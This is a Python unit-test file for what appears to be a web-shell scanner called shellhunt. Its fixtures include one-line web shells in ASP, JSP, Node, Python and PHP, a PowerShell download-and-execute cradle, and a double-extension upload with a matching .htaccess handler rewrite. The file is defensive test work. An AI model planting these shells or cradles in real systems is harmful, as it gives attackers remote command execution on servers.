"""v4: multi-language rules, correlation scoring, explanations."""
import tempfile
import unittest
from pathlib import Path

from shellhunt.reporting import build_report, build_sarif_report
from shellhunt.scanner import (
    Finding,
    analyze_content,
    calculate_score,
    scan_directory,
    verdict_label,
)


def categories(text):
    return {f.category for f in analyze_content(text)}


class MultiLanguageRulesTests(unittest.TestCase):
    def test_asp_shell(self):
        text = '<% Set s=Server.CreateObject("WScript.Shell")\ns.Run Request.Form("c") %>'
        self.assertTrue({"command_execution", "request_input"} <= categories(text))

    def test_jsp_shell(self):
        text = '<% Runtime.getRuntime().exec(request.getParameter("c")); %>'
        self.assertTrue({"command_execution", "request_input"} <= categories(text))

    def test_node_shell(self):
        text = 'const cp = require("child_process"); cp.exec(req.query.c);'
        self.assertTrue({"command_execution", "request_input"} <= categories(text))

    def test_python_shell(self):
        text = 'import os\nos.system(request.args.get("c"))'
        self.assertTrue({"command_execution", "request_input"} <= categories(text))

    def test_powershell_download_cradle(self):
        text = 'IEX (New-Object Net.WebClient).DownloadString("http://x/y")'
        self.assertTrue({"command_execution", "remote_fetch"} <= categories(text))

    def test_clean_code_not_flagged(self):
        for text in ('print("hello")', "const x = 1 + 2;", "<html>hi</html>"):
            self.assertEqual(calculate_score(analyze_content(text)), 0)


class CorrelationTests(unittest.TestCase):
    def test_request_plus_execution_scores_high(self):
        findings = [Finding("request_input", "x"), Finding("command_execution", "x")]
        self.assertGreaterEqual(calculate_score(findings), 55)

    def test_single_weak_signal_dampened(self):
        alone = calculate_score([Finding("request_input", "x")])
        self.assertLess(alone, 10)

    def test_verdict_labels(self):
        self.assertIn("Likely web shell", verdict_label(80))
        self.assertEqual(verdict_label(0), "Clean")


class ExplanationAndFileChecksTests(unittest.TestCase):
    def test_finding_has_why_and_fix(self):
        finding = Finding("command_execution", "x")
        self.assertTrue(finding.why and finding.fix)

    def test_double_extension_and_htaccess(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "shell.php.jpg").write_text("<?php system($_GET['c']);")
            (root / ".htaccess").write_text(
                "AddHandler application/x-httpd-php .jpg\n"
            )
            (root / "web.config").write_text(
                '<configuration><system.web>'
                '<pages validateRequest="false"/></system.web></configuration>'
            )
            results = {r.path: r for r in scan_directory(root)}
            self.assertIn(
                "double_extension",
                {f.category for f in results["shell.php.jpg"].findings},
            )
            self.assertIn(
                "htaccess_tampering",
                {f.category for f in results[".htaccess"].findings},
            )
            self.assertIn(
                "config_tampering",
                {f.category for f in results["web.config"].findings},
            )
            self.assertTrue(results["shell.php.jpg"].verdict)

    def test_reports_carry_explanations(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "x.php").write_text("<?php eval($_POST['c']);")
            report = build_report(root, scan_directory(root))
            finding = report["results"][0]["findings"][0]
            self.assertTrue(finding["why"] and finding["fix"])
            sarif = build_sarif_report(report)
            message = sarif["runs"][0]["results"][0]["message"]["text"]
            self.assertIn("Why:", message)
            self.assertIn("Fix:", message)


if __name__ == "__main__":
    unittest.main()
